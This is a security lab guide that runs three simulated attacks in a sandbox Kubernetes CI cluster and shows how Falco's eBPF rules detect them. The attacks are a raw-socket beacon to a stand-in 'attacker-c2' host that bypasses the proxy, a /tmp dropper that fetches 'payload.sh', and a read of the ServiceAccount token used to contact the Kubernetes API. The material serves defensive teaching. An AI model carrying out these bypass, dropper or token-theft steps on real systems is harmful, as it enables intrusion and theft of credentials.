# Lab 03 — Proxy Bypass & Kernel eBPF Detection

**Goal:** Understand why an HTTP proxy alone is insufficient for CI/CD security, and watch Falco's eBPF syscall sensor catch **raw socket C2 beacons**, **`/tmp` dropper binaries**, and **Kubernetes API recon**.

> **v4 Default Profile Note:** `make run-job` defaults to **`PROFILE=hardened`** (non-root UID `1000`, `readOnlyRootFilesystem: true`, `automountServiceAccountToken=false`, **no** PR `/secrets` mount, and **no** `CI_DEPLOY_TOKEN`). Scenarios 2 and 3 below explicitly pass **`PROFILE=legacy`** where writable `/tmp` or a mounted ServiceAccount token is required for the classroom exercise; under the hardened default, those prerequisites are blocked or removed at the pod spec layer.

---

## Scenario 1: Reverse Shell / Proxy Bypass (`attack-reverse-shell`)

Click **Clear Telemetry** in `http://localhost:8180`, then run (works under the default `PROFILE=hardened` since it needs no secret or SA token):

```bash
make run-job JOB=attack-reverse-shell
```

What `services/runners/attack-reverse-shell.sh` does:
- Ignores `HTTP_PROXY` completely and uses Python `socket.create_connection(("attacker-c2.ci-system.svc.cluster.local", 4444))`.
- Sends a beacon containing `id` and hostname, and holds the socket open for 12 seconds.

**Observe:**
- **Egress Proxy Audit Log:** **0 new requests!** Even if `egress-proxy` is in `IPS (Block)` mode, it cannot see raw TCP sockets that never talk to port `3128`.
- **Falco Alert:** Fires `CI Direct Outbound Proxy Bypass` (`CRITICAL`) showing the exact destination IP, port `4444`, process `python3`, and pod name.
- *(See [Lab 05](05-automated-response-and-hardening.md) and [Lab 09](09-networkpolicy-proof.md) for how a Kubernetes `NetworkPolicy` closes this L3/L4 bypass at the network layer.)*

---

## Scenario 2: Staged Malware Dropper (`attack-dropper-exec`)

Click **Clear Telemetry**, ensure Egress Proxy is in `IDS (Detect)` mode, and run with `PROFILE=legacy` (so `/tmp` is writable for staging):

```bash
make run-job JOB=attack-dropper-exec PROFILE=legacy
```

> **What happens under default `PROFILE=hardened`?** Because `readOnlyRootFilesystem: true` is enforced, writing `/tmp/payload.sh` and `/tmp/stage-helper` fails (`Cannot write to /tmp (readOnlyRootFilesystem active!)`). The Egress Proxy still sees `GET /payload.sh`, while Falco's `/tmp` execution rule does not fire because the binary could not be staged.

**Observe (`PROFILE=legacy`):**
- Egress Proxy logs `GET http://attacker-c2.ci-system.svc.cluster.local:9000/payload.sh`.
- Falco fires `CI Execution from Temp Directory` (`CRITICAL`) on `execve` because `/tmp/stage-helper` has `proc.exepath` starting with `/tmp/`.

---

## Scenario 3: Kubernetes ServiceAccount Recon (`attack-k8s-recon`)

Click **Clear Telemetry**, then run with `PROFILE=legacy` so Kubernetes mounts a ServiceAccount token:

```bash
make run-job JOB=attack-k8s-recon PROFILE=legacy
```

> **What happens under default `PROFILE=hardened`?** `automountServiceAccountToken=false` omits `/var/run/secrets/kubernetes.io/serviceaccount/token` entirely. The script prints `Token NOT present ... (automountServiceAccountToken=false)` and exits `0` with no Falco alert.

**Observe (`PROFILE=legacy`):**
- With `PROFILE=legacy`, Kubernetes mounts a ServiceAccount token at `/var/run/secrets/kubernetes.io/serviceaccount/token` inside the pod.
- Falco fires **both**:
  1. `CI Kubernetes ServiceAccount Token Read` (`openat` on the SA token path)
  2. `CI Direct Outbound Proxy Bypass` (`connect` to Kubernetes API `:443` or internal cluster IP, bypassing `:3128`)

**Next:** [Lab 04 — Falco Rule Engineering & Tuning](04-rule-engineering-and-tuning.md)
